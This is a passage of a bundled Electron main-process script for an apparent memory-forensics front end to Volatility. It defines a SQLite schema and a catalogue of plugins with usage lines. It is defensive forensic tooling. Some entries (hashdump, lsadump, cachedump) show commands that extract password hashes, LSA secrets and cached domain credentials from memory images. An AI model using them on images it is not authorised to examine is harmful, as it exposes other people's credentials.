"use strict";
const electron = require("electron");
const path = require("path");
const net = require("net");
const express = require("express");
const cors = require("cors");
const fs = require("fs");
const Database = require("better-sqlite3");
const betterSqlite3 = require("drizzle-orm/better-sqlite3");
const sqliteCore = require("drizzle-orm/sqlite-core");
const drizzleOrm = require("drizzle-orm");
const child_process = require("child_process");
const multer = require("multer");
function _interopNamespaceDefault(e) {
  const n = Object.create(null, { [Symbol.toStringTag]: { value: "Module" } });
  if (e) {
    for (const k in e) {
      if (k !== "default") {
        const d = Object.getOwnPropertyDescriptor(e, k);
        Object.defineProperty(n, k, d.get ? d : {
          enumerable: true,
          get: () => e[k]
        });
      }
    }
  }
  n.default = e;
  return Object.freeze(n);
}
const net__namespace = /* @__PURE__ */ _interopNamespaceDefault(net);
const is = {
  dev: !electron.app.isPackaged
};
const platform = {
  isWindows: process.platform === "win32",
  isMacOS: process.platform === "darwin",
  isLinux: process.platform === "linux"
};
const electronApp = {
  setAppUserModelId(id) {
    if (platform.isWindows)
      electron.app.setAppUserModelId(is.dev ? process.execPath : id);
  },
  setAutoLaunch(auto) {
    if (platform.isLinux)
      return false;
    const isOpenAtLogin = () => {
      return electron.app.getLoginItemSettings().openAtLogin;
    };
    if (isOpenAtLogin() !== auto) {
      electron.app.setLoginItemSettings({
        openAtLogin: auto,
        path: process.execPath
      });
      return isOpenAtLogin() === auto;
    } else {
      return true;
    }
  },
  skipProxy() {
    return electron.session.defaultSession.setProxy({ mode: "direct" });
  }
};
const optimizer = {
  watchWindowShortcuts(window, shortcutOptions) {
    if (!window)
      return;
    const { webContents } = window;
    const { escToCloseWindow = false, zoom = false } = shortcutOptions || {};
    webContents.on("before-input-event", (event, input) => {
      if (input.type === "keyDown") {
        if (!is.dev) {
          if (input.code === "KeyR" && (input.control || input.meta))
            event.preventDefault();
        } else {
          if (input.code === "F12") {
            if (webContents.isDevToolsOpened()) {
              webContents.closeDevTools();
            } else {
              webContents.openDevTools({ mode: "undocked" });
              console.log("Open dev tool...");
            }
          }
        }
        if (escToCloseWindow) {
          if (input.code === "Escape" && input.key !== "Process") {
            window.close();
            event.preventDefault();
          }
        }
        if (!zoom) {
          if (input.code === "Minus" && (input.control || input.meta))
            event.preventDefault();
          if (input.code === "Equal" && input.shift && (input.control || input.meta))
            event.preventDefault();
        }
      }
    });
  },
  registerFramelessWindowIpc() {
    electron.ipcMain.on("win:invoke", (event, action) => {
      const win = electron.BrowserWindow.fromWebContents(event.sender);
      if (win) {
        if (action === "show") {
          win.show();
        } else if (action === "showInactive") {
          win.showInactive();
        } else if (action === "min") {
          win.minimize();
        } else if (action === "max") {
          const isMaximized = win.isMaximized();
          if (isMaximized) {
            win.unmaximize();
          } else {
            win.maximize();
          }
        } else if (action === "close") {
          win.close();
        }
      }
    });
  }
};
const sessionsTable = sqliteCore.sqliteTable("sessions", {
  id: sqliteCore.integer("id").primaryKey({ autoIncrement: true }),
  name: sqliteCore.text("name").notNull(),
  fileName: sqliteCore.text("file_name"),
  filePath: sqliteCore.text("file_path"),
  profile: sqliteCore.text("profile"),
  status: sqliteCore.text("status").notNull().default("created"),
  createdAt: sqliteCore.text("created_at").notNull().default(drizzleOrm.sql`(datetime('now'))`),
  updatedAt: sqliteCore.text("updated_at").notNull().default(drizzleOrm.sql`(datetime('now'))`)
});
const pluginRunsTable = sqliteCore.sqliteTable("plugin_runs", {
  id: sqliteCore.integer("id").primaryKey({ autoIncrement: true }),
  sessionId: sqliteCore.integer("session_id").notNull(),
  pluginName: sqliteCore.text("plugin_name").notNull(),
  category: sqliteCore.text("category").notNull().default("misc"),
  profile: sqliteCore.text("profile"),
  args: sqliteCore.text("args"),
  status: sqliteCore.text("status").notNull().default("pending"),
  output: sqliteCore.text("output"),
  parsedOutput: sqliteCore.text("parsed_output"),
  durationMs: sqliteCore.integer("duration_ms"),
  startedAt: sqliteCore.text("started_at"),
  completedAt: sqliteCore.text("completed_at"),
  createdAt: sqliteCore.text("created_at").notNull().default(drizzleOrm.sql`(datetime('now'))`)
});
const timelineEventsTable = sqliteCore.sqliteTable("timeline_events", {
  id: sqliteCore.integer("id").primaryKey({ autoIncrement: true }),
  sessionId: sqliteCore.integer("session_id").notNull(),
  timestamp: sqliteCore.text("timestamp"),
  eventType: sqliteCore.text("event_type").notNull(),
  description: sqliteCore.text("description").notNull(),
  source: sqliteCore.text("source").notNull(),
  data: sqliteCore.text("data")
});
let _db = null;
function initDb(dbPath) {
  const dir = path.dirname(dbPath);
  if (!fs.existsSync(dir)) {
    fs.mkdirSync(dir, { recursive: true });
  }
  const sqlite = new Database(dbPath);
  sqlite.pragma("journal_mode = WAL");
  sqlite.pragma("foreign_keys = ON");
  sqlite.exec(`
    CREATE TABLE IF NOT EXISTS sessions (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      name TEXT NOT NULL,
      file_name TEXT,
      file_path TEXT,
      profile TEXT,
      status TEXT NOT NULL DEFAULT 'created',
      created_at TEXT NOT NULL DEFAULT (datetime('now')),
      updated_at TEXT NOT NULL DEFAULT (datetime('now'))
    );

    CREATE TABLE IF NOT EXISTS plugin_runs (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      session_id INTEGER NOT NULL REFERENCES sessions(id) ON DELETE CASCADE,
      plugin_name TEXT NOT NULL,
      category TEXT NOT NULL DEFAULT 'misc',
      profile TEXT,
      args TEXT,
      status TEXT NOT NULL DEFAULT 'pending',
      output TEXT,
      parsed_output TEXT,
      duration_ms INTEGER,
      started_at TEXT,
      completed_at TEXT,
      created_at TEXT NOT NULL DEFAULT (datetime('now'))
    );

    CREATE TABLE IF NOT EXISTS timeline_events (
      id INTEGER PRIMARY KEY AUTOINCREMENT,
      session_id INTEGER NOT NULL REFERENCES sessions(id) ON DELETE CASCADE,
      timestamp TEXT,
      event_type TEXT NOT NULL,
      description TEXT NOT NULL,
      source TEXT NOT NULL,
      data TEXT
    );
  `);
  _db = betterSqlite3.drizzle(sqlite);
  return _db;
}
function getDb() {
  if (!_db) throw new Error("Database not initialized. Call initDb() first.");
  return _db;
}
const PLUGIN_CATEGORIES = {
  processes: [
    "pslist",
    "pstree",
    "psscan",
    "cmdline",
    "dlllist",
    "handles",
    "getsids",
    "privs",
    "envars",
    "verinfo",
    "procdump",
    "memdump",
    "ldrmodules",
    "thrdscan",
    "atoms",
    "atomscan",
    "deskscan",
    "wintree",
    "eventhooks",
    "messagehooks",
    "clipboard",
    "screenshot"
  ],
  network: [
    "connections",
    "connscan",
    "sockets",
    "sockscan",
    "netscan"
  ],
  registry: [
    "hivelist",
    "hivedump",
    "printkey",
    "hashdump",
    "lsadump",
    "userassist",
    "shellbags",
    "shimcache",
    "autoruns",
    "cachedump",
    "getservicesids",
    "dumpregistry"
  ],
  files: [
    "filescan",
    "dumpfiles",
    "mftparser",
    "mbrparser",
    "iehistory",
    "mutantscan",
    "symlinkscan"
  ],
  memory: [
    "vaddump",
    "vadinfo",
    "vadwalk",
    "memmap",
    "memdump",
    "pelist",
    "impscan",
    "yarascan",
    "bioskbd"
  ],
  malware: [
    "malfind",
    "apihooks",
    "idt",
    "gdt",
    "modules",
    "modscan",
    "moddump",
    "ssdt",
    "driverirp",
    "callbacks",
    "svcscan",
    "hollowfind"
  ],
  system: [
    "imageinfo",
    "kdbgscan",
    "kpcrscan",
    "driverscan",
    "devicetree",
    "crashinfo",
    "hibinfo",
    "vmwareinfo"
  ],
  linux: [
    "linux_pslist",
    "linux_pstree",
    "linux_psaux",
    "linux_bash",
    "linux_proc_maps",
    "linux_netstat",
    "linux_ifconfig",
    "linux_lsof",
    "linux_find_file",
    "linux_malfind",
    "linux_mount",
    "linux_dmesg",
    "linux_keyboard_notifiers",
    "linux_netfilter",
    "linux_arp",
    "linux_route_cache"
  ],
  mac: [
    "mac_pslist",
    "mac_pstree",
    "mac_bash",
    "mac_netstat",
    "mac_ifconfig",
    "mac_lsof",
    "mac_find_file",
    "mac_dmesg",
    "mac_route",
    "mac_ip_filters"
  ],
  windows: [
    "evtxlogs",
    "winobj",
    "rammap",
    "check_parent_spoof",
    "cobaltstrikeparser",
    "richeaders",
    "imgmalfind",
    "ptemalfind",
    "ptenum",
    "multiyara",
    "passwordmanagers",
    "cryptoscan",
    "openssh_sessionkeys",
    "hyperv",
    "check_fops",
    "check_seqops"
  ],
  vol3: [
    "windows.pslist",
    "windows.psscan",
    "windows.cmdline",
    "windows.dlllist",
    "windows.handles",
    "windows.getsids",
    "windows.privs",
    "windows.envars",
    "windows.malfind",
    "windows.netscan",
    "windows.netstat",
    "windows.registry.hivelist",
    "windows.registry.printkey",
    "windows.hashdump",
    "windows.lsadump",
    "windows.cachedump",
    "windows.filescan",
    "windows.mftscan.MFTScan",
    "windows.mftscan.ADS",
    "windows.ssdt",
    "windows.modules",
    "windows.modscan",
    "windows.driverscan",
    "windows.devicetree",
    "windows.driverirp",
    "windows.callbacks",
    "windows.svcscan",
    "windows.symlinkscan",
    "windows.vadinfo",
    "windows.vadwalk",
    "windows.vadscan",
    "windows.memmap",
    "windows.virtmap",
    "windows.info",
    "windows.kdbgscan",
    "windows.crashinfo",
    "windows.strings",
    "windows.yarascan",
    "linux.pslist",
    "linux.pstree",
    "linux.bash",
    "linux.netstat",
    "linux.lsof",
    "linux.malfind",
    "linux.mount",
    "linux.ifconfig",
    "mac.pslist",
    "mac.pstree",
    "mac.bash",
    "mac.netstat",
    "mac.ifconfig",
    "mac.lsof",
    "mac.malfind"
  ],
  misc: [
    "strings",
    "volshell",
    "patcher",
    "timeliner",
    "multiscan"
  ]
};
const categoryForPlugin = (name) => {
  for (const [cat, plugins] of Object.entries(PLUGIN_CATEGORIES)) {
    if (plugins.includes(name)) return cat;
  }
  return "misc";
};
const ALL_PLUGINS = [
  // ===== PROCESS PLUGINS =====
  {
    name: "pslist",
    category: "processes",
    description: "List running processes by walking the doubly-linked list of EPROCESS structures. May miss hidden processes.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 pslist",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "pstree",
    category: "processes",
    description: "Print process list as a tree showing parent-child relationships.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 pstree",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "tree",
    os: ["Windows"]
  },
  {
    name: "psscan",
    category: "processes",
    description: "Scan for EPROCESS structures using pool tag scanning. Can find terminated and hidden processes.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 psscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "cmdline",
    category: "processes",
    description: "Display process command line arguments.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 cmdline",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null },
      { name: "name", flag: "--name", description: "Process name regex", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "dlllist",
    category: "processes",
    description: "List loaded DLLs for each process.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 dlllist",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "handles",
    category: "processes",
    description: "List open handles for each process (files, registry keys, mutexes, etc.).",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 handles",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null },
      { name: "type", flag: "--object-type", description: "Object type (File, Key, Mutant, etc.)", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "getsids",
    category: "processes",
    description: "Get Security Identifiers (SIDs) associated with each process.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 getsids",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "privs",
    category: "processes",
    description: "Display process privileges, including enabled/disabled state.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 privs",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "envars",
    category: "processes",
    description: "Display process environment variables.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 envars",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "verinfo",
    category: "processes",
    description: "Show version information embedded in PE files loaded by processes.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 verinfo",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "procdump",
    category: "processes",
    description: "Dump a process's executable to disk.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 procdump -D /output/",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to dump", required: false, default: null },
      { name: "dump-dir", flag: "-D", description: "Output directory", required: false, default: "." }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "memdump",
    category: "processes",
    description: "Dump all addressable memory pages of a process.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 memdump --pid=1234 -D /output/",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to dump", required: true, default: null },
      { name: "dump-dir", flag: "-D", description: "Output directory", required: false, default: "." }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  // ===== NETWORK PLUGINS =====
  {
    name: "connections",
    category: "network",
    description: "List active TCP connections (Windows XP/2003 only).",
    usage: "vol.py -f mem.dmp --profile=WinXPSP3x86 connections",
    parameters: [],
    outputType: "table",
    os: ["Windows XP", "Windows 2003"]
  },
  {
    name: "connscan",
    category: "network",
    description: "Scan for TCP connection objects using pool tag scanning (XP/2003). Can find closed connections.",
    usage: "vol.py -f mem.dmp --profile=WinXPSP3x86 connscan",
    parameters: [],
    outputType: "table",
    os: ["Windows XP", "Windows 2003"]
  },
  {
    name: "sockets",
    category: "network",
    description: "List open socket objects (Windows XP/2003 only).",
    usage: "vol.py -f mem.dmp --profile=WinXPSP3x86 sockets",
    parameters: [],
    outputType: "table",
    os: ["Windows XP", "Windows 2003"]
  },
  {
    name: "sockscan",
    category: "network",
    description: "Scan for socket objects using pool tags (XP/2003).",
    usage: "vol.py -f mem.dmp --profile=WinXPSP3x86 sockscan",
    parameters: [],
    outputType: "table",
    os: ["Windows XP", "Windows 2003"]
  },
  {
    name: "netscan",
    category: "network",
    description: "Scan for network artifacts in Windows Vista/7/8/10. Lists TCP/UDP endpoints and connections.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 netscan",
    parameters: [],
    outputType: "table",
    os: ["Windows Vista", "Windows 7", "Windows 8", "Windows 10"]
  },
  // ===== REGISTRY PLUGINS =====
  {
    name: "hivelist",
    category: "registry",
    description: "List registry hives found in memory.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 hivelist",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "hivedump",
    category: "registry",
    description: "Dump a registry hive from memory.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 hivedump -o 0xaddr",
    parameters: [
      { name: "offset", flag: "-o", description: "Hive offset (from hivelist)", required: true, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "printkey",
    category: "registry",
    description: "Print a registry key and its values.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 printkey -K 'SOFTWARE\\Microsoft\\Windows'",
    parameters: [
      { name: "hive-offset", flag: "-o", description: "Hive offset (from hivelist)", required: false, default: null },
      { name: "key", flag: "-K", description: "Registry key path", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "hashdump",
    category: "registry",
    description: "Dump Windows password hashes (NTLM) from SAM and SYSTEM hives.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 hashdump",
    parameters: [
      { name: "sys-offset", flag: "-y", description: "SYSTEM hive offset", required: false, default: null },
      { name: "sam-offset", flag: "-s", description: "SAM hive offset", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "lsadump",
    category: "registry",
    description: "Dump LSA secrets from registry (service passwords, cached credentials).",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 lsadump",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "userassist",
    category: "registry",
    description: "Show UserAssist registry keys tracking GUI program execution history.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 userassist",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "shellbags",
    category: "registry",
    description: "Inspect ShellBag registry entries tracking folder navigation history.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 shellbags",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "shimcache",
    category: "registry",
    description: "Parse AppCompatCache (Shimcache) registry artifact for program execution history.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 shimcache",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  // ===== FILES PLUGINS =====
  {
    name: "filescan",
    category: "files",
    description: "Scan for FILE_OBJECT structures in memory using pool tag scanning.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 filescan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "dumpfiles",
    category: "files",
    description: "Extract file objects from memory (cached files, memory-mapped files).",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 dumpfiles -Q 0xaddr -D /output/",
    parameters: [
      { name: "phys-offset", flag: "-Q", description: "Physical offset of FILE_OBJECT", required: true, default: null },
      { name: "dump-dir", flag: "-D", description: "Output directory", required: false, default: "." },
      { name: "regex", flag: "-r", description: "Filename regex filter", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "mftparser",
    category: "files",
    description: "Parse Master File Table (MFT) entries for NTFS filesystem artifacts.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 mftparser",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "mbrparser",
    category: "files",
    description: "Scan for and parse potential Master Boot Records.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 mbrparser",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  // ===== MEMORY PLUGINS =====
  {
    name: "vaddump",
    category: "memory",
    description: "Dump VAD (Virtual Address Descriptor) regions for a process.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 vaddump --pid=1234 -D /output/",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to dump", required: false, default: null },
      { name: "dump-dir", flag: "-D", description: "Output directory", required: false, default: "." }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "vadinfo",
    category: "memory",
    description: "Display VAD node information for processes.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 vadinfo --pid=1234",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to inspect", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "vadwalk",
    category: "memory",
    description: "Walk the VAD tree for a process.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 vadwalk --pid=1234",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to walk", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "memmap",
    category: "memory",
    description: "Print the memory map of a process.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 memmap --pid=1234",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to map", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  // ===== MALWARE ANALYSIS PLUGINS =====
  {
    name: "malfind",
    category: "malware",
    description: "Find hidden/injected code and DLLs in process memory using VAD and PE header heuristics.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 malfind",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to scan", required: false, default: null },
      { name: "dump-dir", flag: "-D", description: "Dump suspicious regions to directory", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "apihooks",
    category: "malware",
    description: "Detect API hooks in process memory (inline hooks, IAT hooks, EAT hooks).",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 apihooks",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to check", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "idt",
    category: "malware",
    description: "Display the Interrupt Descriptor Table entries and detect hooking.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 idt",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "gdt",
    category: "malware",
    description: "Display the Global Descriptor Table.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 gdt",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "modules",
    category: "malware",
    description: "List loaded kernel modules by traversing the PsLoadedModuleList.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 modules",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "modscan",
    category: "malware",
    description: "Scan for kernel modules using pool tag scanning. Finds hidden/unlinked modules.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 modscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "moddump",
    category: "malware",
    description: "Dump a kernel driver to disk.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 moddump -D /output/",
    parameters: [
      { name: "dump-dir", flag: "-D", description: "Output directory", required: false, default: "." },
      { name: "regex", flag: "-r", description: "Module name regex", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "ssdt",
    category: "malware",
    description: "Display the System Service Descriptor Table entries and detect hooking.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 ssdt",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "driverirp",
    category: "malware",
    description: "Display IRP (I/O Request Packet) handler functions for drivers.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 driverirp",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "callbacks",
    category: "malware",
    description: "Print system-wide notification routines registered by kernel drivers.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 callbacks",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "svcscan",
    category: "malware",
    description: "Scan for Windows services in memory.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 svcscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "hollowfind",
    category: "malware",
    description: "Detect process hollowing by comparing in-memory vs on-disk PE headers.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 hollowfind",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to check", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  // ===== SYSTEM PLUGINS =====
  {
    name: "imageinfo",
    category: "system",
    description: "Identify the operating system profile of a memory image. Essential first step.",
    usage: "vol.py -f mem.dmp imageinfo",
    parameters: [],
    outputType: "text",
    os: ["Windows", "Linux", "Mac"]
  },
  {
    name: "kdbgscan",
    category: "system",
    description: "Scan for and validate potential KDBG values (debug block).",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 kdbgscan",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "kpcrscan",
    category: "system",
    description: "Scan for potential KPCR (Kernel Processor Control Region) structures.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 kpcrscan",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "driverscan",
    category: "system",
    description: "Scan for DRIVER_OBJECT structures using pool tag scanning.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 driverscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "devicetree",
    category: "system",
    description: "Show the device tree for loaded drivers.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 devicetree",
    parameters: [],
    outputType: "tree",
    os: ["Windows"]
  },
  {
    name: "crashinfo",
    category: "system",
    description: "Display information from a Windows crash dump header.",
    usage: "vol.py -f mem.dmp crashinfo",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "hibinfo",
    category: "system",
    description: "Display information from a Windows hibernation file.",
    usage: "vol.py -f mem.dmp hibinfo",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "vmwareinfo",
    category: "system",
    description: "Display information from a VMware snapshot or suspend file.",
    usage: "vol.py -f mem.dmp vmwareinfo",
    parameters: [],
    outputType: "text",
    os: ["Windows", "Linux", "Mac"]
  },
  // ===== MISC PLUGINS =====
  {
    name: "strings",
    category: "misc",
    description: "Map physical memory offset of a string back to process virtual memory.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 strings -s strings.txt",
    parameters: [
      { name: "strings-file", flag: "-s", description: "File containing strings (one per line)", required: true, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "volshell",
    category: "misc",
    description: "Interactive Python shell for manual memory analysis and scripting.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 volshell",
    parameters: [],
    outputType: "text",
    os: ["Windows", "Linux", "Mac"]
  },
  {
    name: "timeliner",
    category: "misc",
    description: "Create a timeline of events from various memory artifacts.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 timeliner",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "patcher",
    category: "misc",
    description: "Patch process or kernel memory based on a signature file.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 patcher -x sig.hex",
    parameters: [
      { name: "xml", flag: "-x", description: "XML signature file path", required: true, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "multiscan",
    category: "misc",
    description: "Run multiple scans simultaneously using multiple threads for speed.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 multiscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  // ===== ADDITIONAL PROCESS PLUGINS =====
  {
    name: "ldrmodules",
    category: "processes",
    description: "Detect DLL unlinked from loader lists — useful for finding hidden injected DLLs.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 ldrmodules",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "thrdscan",
    category: "processes",
    description: "Scan for ETHREAD objects using pool tag scanning. Finds hidden threads.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 thrdscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "atoms",
    category: "processes",
    description: "List atom tables and their entries. Atoms are global string/ID mappings used by Windows GUI.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 atoms",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "atomscan",
    category: "processes",
    description: "Scan for atom table objects using pool tags.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 atomscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "deskscan",
    category: "processes",
    description: "List all desktop objects and their associated window stations.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 deskscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "wintree",
    category: "processes",
    description: "Display the tree of windows associated with each desktop.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 wintree",
    parameters: [],
    outputType: "tree",
    os: ["Windows"]
  },
  {
    name: "eventhooks",
    category: "processes",
    description: "Detect Windows event hooks (SetWindowsHookEx) for keylogging or injection.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 eventhooks",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "messagehooks",
    category: "processes",
    description: "List Windows message hooks installed on threads.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 messagehooks",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "clipboard",
    category: "processes",
    description: "Extract clipboard contents from memory.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 clipboard",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "screenshot",
    category: "processes",
    description: "Save screenshots from each desktop session as BMP files.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 screenshot -D /output/",
    parameters: [
      { name: "dump-dir", flag: "-D", description: "Output directory for BMP screenshots", required: false, default: "." }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  // ===== ADDITIONAL REGISTRY PLUGINS =====
  {
    name: "autoruns",
    category: "registry",
    description: "Parse autorun registry keys for persistence (Run, RunOnce, services, etc.).",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 autoruns",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "cachedump",
    category: "registry",
    description: "Dump cached domain credentials from the registry (MSCache).",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 cachedump",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "getservicesids",
    category: "registry",
    description: "Get SIDs for all services from the registry.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 getservicesids",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "dumpregistry",
    category: "registry",
    description: "Dump all registry hives found in memory to disk.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 dumpregistry -D /output/",
    parameters: [
